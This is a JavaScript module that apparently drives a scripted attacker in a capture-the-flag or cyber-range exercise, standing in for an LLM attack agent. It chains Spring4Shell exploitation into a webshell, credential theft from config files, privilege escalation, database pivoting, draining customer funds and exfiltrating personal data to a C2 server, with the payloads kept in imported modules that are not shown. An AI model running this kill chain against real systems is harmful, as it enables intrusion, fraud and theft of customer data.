// Deterministic attacker. Runs the same kill chain as the LLM agent, in a fixed
// order, with no API key required. Still discovers every scenario value on the
// target, so it works against any randomized deployment on any platform.

import { report, show } from "./log.js";
import { TARGET_URL, C2_URL } from "./config.js";
import { host, probeTarget, exploitSpring4shell, runNative } from "./webshell.js";
import {
  DISCOVERY, loot, readAppConfig, findUserFlag, drainVip, findPrivesc,
  lootPrivileged, pivotToDatabase, exfiltrateCustomers, submitFlag,
} from "./postex.js";

export async function runScripted() {
  console.log(`\x1b[1;35m[sirius]\x1b[0m scripted attacker online — target ${TARGET_URL}, C2 ${C2_URL}\n`);

  report("Recon (T1595)", "Fingerprinting the web application");
  show("health", JSON.stringify(await probeTarget("/api/health")));
  show("profile", JSON.stringify(await probeTarget("/api/profile")));

  report("Initial Access (T1190)", "Spring4Shell (CVE-2022-22965) -> JSP webshell");
  const ex = await exploitSpring4shell();
  if (!ex.live) {
    console.error("   [!] webshell did not come up — aborting.");
    process.exitCode = 1;
    return;
  }
  show("webshell", `${ex.webshellUrl}  os=${host.os}  user=${host.user}  catalina.base=${host.catalinaBase}`);

  report("Discovery (T1082/T1057/T1016/T1083)", `Enumerating the compromised ${host.os} host`);
  for (const [label, cmd] of DISCOVERY[host.os] || DISCOVERY.linux) {
    show(label, (await runNative({ linux: cmd, windows: cmd })).output);
  }

  report("Credential Access (T1552.001)", "Reading DB credentials from the app config file");
  const cfg = await readAppConfig();
  show("config", cfg.raw);
  if (!loot.appDb) {
    console.error("   [!] could not parse DB credentials — aborting.");
    process.exitCode = 1;
    return;
  }

  report("Collection — USER FLAG (T1213)", "Searching customer data as the app account");
  const uf = await findUserFlag();
  show("secure_messages", uf.output);
  if (uf.flag) show("submit user flag", await submitFlag("user", uf.flag));

  report("Impact (T1565.001)", "Draining the VIP customer from the web tier");
  const d = await drainVip();
  show("drain", d.ok ? `${d.username}: $${d.stolen} moved out\n${d.output}` : d.output);

  report("Privilege Escalation (T1548 / T1543 / T1053)", "Hunting for a path to root/SYSTEM");
  const pe = await findPrivesc();
  show(`vector=${pe.vector || "none found"}`, pe.output);

  report("Credential Access — privileged (T1552.001)", "Reading root-only loot: root flag + DBA credentials");
  const lp = await lootPrivileged();
  show("privileged read", lp.output);
  if (lp.flag) show("submit root flag", await submitFlag("root", lp.flag));

  if (loot.adminDb) {
    report("Lateral Movement (T1210 / T1059)", `Pivoting to the database server ${loot.adminDb.host} via COPY ... FROM PROGRAM`);
    const pv = await pivotToDatabase();
    show(`db server (${pv.dbOs})`, pv.output);
    if (pv.flag) show("submit db flag", await submitFlag("db", pv.flag));
  } else {
    console.log("   [!] no DBA credentials — skipping lateral movement");
  }

  report("Collection + Exfiltration (T1005 / T1041)", "Dumping customer PII and shipping it to C2");
  show("exfiltrated", (await exfiltrateCustomers()).output);

  const got = Object.keys(loot.flags);
  console.log(`\n\x1b[1;35m[sirius]\x1b[0m Engagement complete — flags captured: ${got.length ? got.join(", ") : "none"}.`);
}
